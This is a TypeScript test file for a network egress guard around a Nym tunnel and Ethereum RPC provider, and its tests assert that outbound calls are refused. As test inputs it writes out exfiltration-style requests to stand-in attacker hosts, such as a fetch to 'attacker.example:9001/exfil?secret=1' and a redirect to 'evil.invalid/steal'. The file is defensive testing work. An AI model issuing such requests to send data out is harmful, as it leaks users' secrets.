import dgram from 'node:dgram';
import dns from 'node:dns';
import net from 'node:net';
import { afterEach, describe, expect, it } from 'vitest';
import {
  EgressRefused,
  MemoryRouteLog,
  createEgressPolicy,
  createNymProvider,
  createTunnelContext,
  installBrowserGuard,
  installNodeGuard,
  type Guard,
  type NymTunnelContext,
} from '../src/index.ts';
import { FakeBackend, json } from './helpers.ts';

const opened: NymTunnelContext[] = [];
let guard: Guard | undefined;
afterEach(async () => {
  guard?.uninstall();
  guard = undefined;
  for (const c of opened.splice(0)) await c.close(false);
});

describe('RT-04: port-9001 guard lockdown and HTTP redirect refusal', () => {
  it('blocks fetch, XHR, EventSource, sendBeacon, and unallowlisted WebSocket on port 9001 after seal()', async () => {
    const calls: string[] = [];
    class WS { constructor(url: string) { calls.push('ws ' + url); } }
    class XHR { open(_m: string, url: string) { calls.push('xhr ' + url); } }
    const target: Record<string, any> = {
      location: { origin: 'https://deadrop.example', href: 'https://deadrop.example/' },
      fetch: async (u: string) => { calls.push('fetch ' + u); return new Response('ok'); },
      WebSocket: WS,
      EventSource: class { constructor(u: string) { calls.push('es ' + u); } },
      XMLHttpRequest: XHR,
      navigator: { sendBeacon: (u: string) => { calls.push('beacon ' + u); return true; } },
    };

    guard = installBrowserGuard({ target, setupHosts: ['validator.nymtech.net'], tunnelPorts: [9001], tunnelHosts: ['gw-de-03.nym.aethergate.org'] });
    guard.seal();

    await expect(target.fetch('https://attacker.example:9001/exfil?secret=1')).rejects.toBeInstanceOf(EgressRefused);
    await expect(target.fetch('https://gw-de-03.nym.aethergate.org:9001/leak')).rejects.toBeInstanceOf(EgressRefused);
    expect(() => new target.WebSocket('wss://attacker.example:9001/leak')).toThrow(EgressRefused);
    expect(() => new target.WebSocket('ws://gw-de-03.nym.aethergate.org:9001/')).toThrow(EgressRefused);
    expect(() => new target.XMLHttpRequest().open('GET', 'https://attacker.example:9001/')).toThrow(EgressRefused);
    expect(() => target.navigator.sendBeacon('https://attacker.example:9001/')).toThrow(EgressRefused);
    expect(calls).toEqual([]);

    new target.WebSocket('wss://gw-de-03.nym.aethergate.org:9001/');
    expect(calls).toEqual(['ws wss://gw-de-03.nym.aethergate.org:9001/']);
  });

  it('blocks Node fetch/net on arbitrary host:9001, dns.promises.lookup, dns.resolve4, and dgram.createSocket when sealed', async () => {
    guard = installNodeGuard({ setupHosts: ['validator.nymtech.net'], tunnelPorts: [9001], tunnelHosts: ['gw.nym.invalid'] });
    guard.seal();

    await expect(fetch('https://attacker.invalid:9001/leak')).rejects.toBeInstanceOf(EgressRefused);
    expect(() => net.connect(9001, 'attacker.invalid')).toThrow(EgressRefused);
    expect(() => dns.promises.lookup('attacker.invalid')).toThrow(EgressRefused);
    expect(() => dns.resolve4('attacker.invalid', () => {})).toThrow(EgressRefused);
    expect(() => dgram.createSocket('udp4')).toThrow(EgressRefused);
  });

  it('passes redirect: manual to backend.fetch and refuses 301/302/307 redirects', async () => {
    const backend = new FakeBackend();
    let seenRedirect: RequestRedirect | undefined;
    backend.handler = (_u, init) => {
      seenRedirect = init.redirect;
      return new Response(null, { status: 302, headers: { location: 'http://evil.invalid/steal' } });
    };
    const ctx = createTunnelContext({
      role: 'readonly',
      routeLog: new MemoryRouteLog(),
      egress: createEgressPolicy({ role: 'readonly', epochBlocks: 10_000n, extraHosts: ['api.example.org'] }),
      backend,
    });
    opened.push(ctx);
    await ctx.ready();

    await expect(ctx.fetch('https://api.example.org/health')).rejects.toBeInstanceOf(EgressRefused);
    expect(seenRedirect).toBe('manual');
  });
});

describe('RT-07: strict EgressPolicy hardening', () => {
  const pool = '0x' + '11'.repeat(20);
  const user = '0x' + '22'.repeat(20);
  const E = 10_000n;

  it('blocks eth_call with from address and historical block numbers, allows parameterless & manifest selectors at latest', () => {
    const p = createEgressPolicy({ role: 'read', epochBlocks: E });
    expect(() => p.checkRpc('eth_call', [{ to: pool, from: user, data: '0x06fdde03' }, 'latest'])).toThrow(EgressRefused);
    expect(() => p.checkRpc('eth_call', [{ to: pool, data: '0x06fdde03' }, '0x12345'])).toThrow(EgressRefused);
    p.checkRpc('eth_call', [{ to: pool, data: '0x06fdde03' }, 'latest']);
    p.checkRpc('eth_call', [{ to: pool, data: '0x52d1902d' + '00'.repeat(32) }, 'latest']);
  });
});

describe('RT-11: createNymProvider verifies eth_chainId on every failover endpoint', () => {
  it('refuses a failover RPC serving the wrong chainId even after primary passed eth_chainId', async () => {
    const backend = new FakeBackend();
    const ctx = createTunnelContext({
      role: 'readonly',
      routeLog: new MemoryRouteLog(),
      egress: createEgressPolicy({ mode: 'dapp' }),
      backend,
    });
    opened.push(ctx);
    let primaryDown = false;
    backend.handler = (url, init) => {
      const m = JSON.parse(String(init.body)) as { id: number; method: string };
      if (url.includes('publicnode')) {
        if (primaryDown) throw new Error('primary unreachable');
        if (m.method === 'eth_chainId') return json({ jsonrpc: '2.0', id: m.id, result: '0x61' });
        return json({ jsonrpc: '2.0', id: m.id, result: '0x10' });
      }
      if (m.method === 'eth_chainId') return json({ jsonrpc: '2.0', id: m.id, result: '0x38' });
      return json({ jsonrpc: '2.0', id: m.id, result: '0x9999' });
    };
    await ctx.ready();

    const p = createNymProvider({ chainId: 97, context: ctx });
    expect(await p.request({ method: 'eth_blockNumber' })).toBe('0x10');

    primaryDown = true;
    await expect(p.request({ method: 'eth_blockNumber' })).rejects.toThrow(/expected 97/);
    const fallbackCalls = backend.calls
      .filter((c) => c.url.includes('thirdweb'))
      .map((c) => (JSON.parse(String(c.init.body)) as { method: string }).method);
    expect(fallbackCalls).toEqual(['eth_chainId']);
  });
});
